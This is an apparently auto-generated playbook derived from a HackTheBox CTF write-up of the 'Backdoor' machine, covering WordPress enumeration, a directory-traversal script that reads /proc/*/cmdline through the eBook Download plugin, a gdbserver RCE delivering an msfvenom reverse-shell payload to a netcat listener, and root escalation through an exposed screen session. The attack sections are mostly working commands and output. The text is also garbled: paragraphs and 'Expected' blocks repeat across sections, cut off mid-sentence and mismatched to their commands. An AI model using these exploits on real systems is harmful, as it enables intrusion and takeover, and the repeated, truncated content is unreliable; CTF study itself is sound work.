# Backdoor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17E5BBE8C037FCA6`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Backdoor/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Backdoor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Backdoor machine, you'll learn: Enumerating and exploiting WordPress plugin, gdbserver RCE, privilege escalation via hijacking screen session, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Backdoor machine, you'll learn: Enumerating and exploiting WordPress plugin, gdbserver RCE, privilege escalation via hijacking screen session, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Backdoor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on port 80
- HTTP on port 80 (command 2)
- HTTP on port 80 (command 3)

## Tools

nmap, gobuster, curl, netcat, python, gdb, file

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:12:20(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:12:26(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE REASON  VERSION
22/tcp   open  ssh     syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b4:de:43:38:46:57:db:4c:21:3b:69:f3:db:3c:62:88 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDqz2EAb2SBSzEIxcu+9dzgUZzDJGdCFWjwuxjhwtpq3sGiUQ1jgwf7h5BE+AlYhSX0oqoOLPKA/QHLxvJ9sYz0ijBL7aEJU8tYHchYMCMu0e8a71p3UGirTjn2tBVe3RSCo/XRQOM/ztrBzlqlKHcqMpttqJHphVA0/1dP7uoLCJlAOOWnW0K311DXkxfOiKRc2izbgfgimMDR4T1C17/oh9355TBgGGg2F7AooUpdtsahsiFItCRkvVB1G7DQiGqRTWsFaKBkHPVMQFaLEm5DK9H7PRwE+UYCah/Wp95NkwWj3u3H93p4V2y0Y6kdjF/L+BRmB44XZXm2Vu7BN0ouuT1SP3zu8YUe3FHshFIml7Ac/8zL1twLpnQ9Hv8KXnNKPoHgrU+sh35cd0JbCqyPFG5yziL8smr7Q4z9/XeATKzL4bcjG87sGtZMtB8alQS7yFA6wmqyWqL

### analysis: HTTP on port 80

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:14:11(HKT)]
└> echo "$RHOSTS backdoor.htb" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)]
└> wpscan --url http://backdoor.htb/ -e ap
[...]
[+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
[...]
[+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09).
 | Found By: Rss Generator (Passive Detection)
 |  - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1
 |  - http://backdoor.htb/index.php/comments/feed/, https://wordpress.org/?v=5.8.1
[...]
[+] Enumerating All Plugins (via Passive Methods)

[i] No plugins Found.
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:25:53(HKT)]
└> wpscan --url http://backdoor.htb/ -e u   
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00  (10 / 10) 100.00% Time: 00:00:00

[i] User(s) Identified:

[+] admin
 | Found By: Rss Generator (Passive Detection)
 | Confirmed By:
 |  Wp Json Api (Aggressive Detection)
 |   - http://backdoor.htb/index.php/wp-json/wp/v2/users/?per_page=100&p

### analysis: HTTP on port 80 (command 2)

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
|_http-generator: WordPress 5.8.1
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)]
└> wpscan --url http://backdoor.htb/ -e ap
[...]
[+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
[...]
[+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09).
 | Found By: Rss Generator (Passive Detection)
 |  - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1
 |  - http://backdoor.htb/index.php/comments/feed/, https://wordpress.org/?v=5.8.1
[...]
[+] Enumerating All Plugins (via Passive Methods)

[i] No plugins Found.
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:25:53(HKT)]
└> wpscan --url http://backdoor.htb/ -e u   
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00  (10 / 10) 100.00% Time: 00:00:00

[i] User(s) Identified:

[+] admin
 | Found By: Rss Generator (Passive Detection)
 | Confirmed By:
 |  Wp Json Api (Aggressive Detection)
 |   - http://backdoor.htb/index.php/wp-json/wp/v2/users/?per_page=100&p

### analysis: HTTP on port 80 (command 3)

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:47:18(HKT)]
└> searchsploit WordPress ebook download
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
WordPress Plugin eBook Download 1.1 - Directory Traversal            | php/webapps/39575.txt
--------------------------------------------------------------------- ---------------------------------
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)]
└> wpscan --url http://backdoor.htb/ -e ap
[...]
[+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
[...]
[+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09).
 | Found By: Rss Generator (Passive Detection)
 |  - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1
 |  - http://backdoor.htb/index.php/comments/feed/, https://wordpress.org/?v=5.8.1
[...]
[+] Enumerating All Plugins (via Passive Methods)

[i] No plugins Found.
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:25:53(HKT)]
└> wpscan --url http://backdoor.htb/ -e u   
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00  (10 / 10) 100.00% Time: 00:00:00

[i] User(s) Identified:

[+] admin
 | Found By: Rss Generator (Passive Detection)
 | Confirmed By:
 |  Wp Json Api (Aggressive Detection)
 |   - http://backdoor.htb/index.php/wp-json/wp/v2/users/?per_page=100&p

### exploitation: Initial Foothold

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:18:50(HKT)]
└> cat /proc/*/cmdline
/sbin/initsplash/lib/systemd/systemd-journaldvmware-vmblock-fuse/run/vmblock-fuse-orw,subtype=vmware-vmblock,default_permissions,allow_other,dev,suid/lib/systemd/systemd-udevd/usr/sbin/haveged--Foreground--[...]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)]
└> python3 enumerate_processes.py
[...]
[+] Found PID 847: /usr/sbin/CRON-f
[+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
[...]
[+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)]
└> msfvenom -p linux/x64/shell_reverse_tcp LHOST=tun0 LPORT=443 PrependFork=true -o rev.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 106 bytes
Saved as: rev.bin
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:51:09(HKT)]
└> python3 50539.py {target_ip}:1337 rev.bin
[+] Connected to target. Preparing exploit
[+] Found x64 arch
[+] Sending payload
[*] Pwned!! Check your listener
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:50:26(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [

### exploitation: Initial Foothold (command 2)

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```python
#!/usr/bin/env python3
import requests

if __name__ == '__main__':
    URL = 'http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../../../../../../../..'
    MINIMUM_PID = 1
    MAXIMUM_PID = 10000 # you can change it to whatever you want

    for pid in range(MINIMUM_PID, MAXIMUM_PID):
        exploitURL = f'{URL}/proc/{pid}/cmdline'
        print(f'[*] Trying PID: {pid}', end='\r')
        exploitResponse = requests.get(exploitURL)

        directoryTraversalPath = f'../../../../../../../../../../proc/{pid}/cmdline'
        scriptTag = 'window.close()'
        responseText = ''
        if directoryTraversalPath in exploitResponse.text:
            responseText = exploitResponse.text.replace(directoryTraversalPath, '')
        if scriptTag in exploitResponse.text:
            responseText = responseText.replace(scriptTag, '')

        isEmptyReponseText = True if len(responseText) == 0 else False
        if not isEmptyReponseText:
            print(f'[+] Found PID {pid}: {responseText}')
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)]
└> python3 enumerate_processes.py
[...]
[+] Found PID 847: /usr/sbin/CRON-f
[+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
[...]
[+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)]
└> msfvenom -p linux/x64/shell_reverse_tcp LHOST=tun0 LPORT=443 PrependFork=true -o rev.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 106 bytes
Saved as: rev.bin
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:51:09(HKT)]
└> python3 50539.py {target_ip}:1337 rev.bin
[+] Connected to target. Preparing exploit
[+] Found x64 arch
[+] Sending payload
[*] Pwned!! Check your listener
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:50:26(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [

### exploitation: Initial Foothold (command 3)

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```bash
while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
while true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)]
└> python3 enumerate_processes.py
[...]
[+] Found PID 847: /usr/sbin/CRON-f
[+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
[...]
[+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done
[...]
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)]
└> msfvenom -p linux/x64/shell_reverse_tcp LHOST=tun0 LPORT=443 PrependFork=true -o rev.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 106 bytes
Saved as: rev.bin
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:51:09(HKT)]
└> python3 50539.py {target_ip}:1337 rev.bin
[+] Connected to target. Preparing exploit
[+] Found x64 arch
[+] Sending payload
[*] Pwned!! Check your listener
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:50:26(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [

### analysis: user to root

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ find / -perm -4000 2>/dev/null
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/at
/usr/bin/su
/usr/bin/sudo
/usr/bin/newgrp
/usr/bin/fusermount
/usr/bin/screen
/usr/bin/umount
/usr/bin/mount
/usr/bin/chsh
/usr/bin/pkexec
```

**Expected:** user@Backdoor:/home/user$ screen
[...]
[Press Space for next page; Return to end.]

$ whoami; id
user
uid=1000(user) gid=1000(user) groups=1000(user)
$ exit
[screen is terminating]
...
user@Backdoor:/home/user$ screen -x root/17902.root    
root@Backdoor:~# whoami; id; hostname; ip a
whoami; id; hostname; ip a
root
uid=0(root) gid=0(root) groups=0(root)
Backdoor
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:ea:4c brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:ea4c/64 scope global dynamic mngtmpaddr 
       valid_lft 86398sec preferred_lft 14398sec
    inet6 fe80::250:56ff:feb9:ea4c/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: user to root (command 2)

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ screen
Please set a terminal type.
```

**Expected:** user@Backdoor:/home/user$ screen
[...]
[Press Space for next page; Return to end.]

$ whoami; id
user
uid=1000(user) gid=1000(user) groups=1000(user)
$ exit
[screen is terminating]
...
user@Backdoor:/home/user$ screen -x root/17902.root    
root@Backdoor:~# whoami; id; hostname; ip a
whoami; id; hostname; ip a
root
uid=0(root) gid=0(root) groups=0(root)
Backdoor
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:ea:4c brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:ea4c/64 scope global dynamic mngtmpaddr 
       valid_lft 86398sec preferred_lft 14398sec
    inet6 fe80::250:56ff:feb9:ea4c/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: user to root (command 3)

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ export TERM=xterm-256color
```

**Expected:** user@Backdoor:/home/user$ screen
[...]
[Press Space for next page; Return to end.]

$ whoami; id
user
uid=1000(user) gid=1000(user) groups=1000(user)
$ exit
[screen is terminating]
...
user@Backdoor:/home/user$ screen -x root/17902.root    
root@Backdoor:~# whoami; id; hostname; ip a
whoami; id; hostname; ip a
root
uid=0(root) gid=0(root) groups=0(root)
Backdoor
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:b9:ea:4c brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/23 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 dead:beef::250:56ff:feb9:ea4c/64 scope global dynamic mngtmpaddr 
       valid_lft 86398sec preferred_lft 14398sec
    inet6 fe80::250:56ff:feb9:ea4c/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: Rooted

root.txt:

**Expected:** root@Backdoor:~# cat /root/root.txt
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Backdoor/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Backdoor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
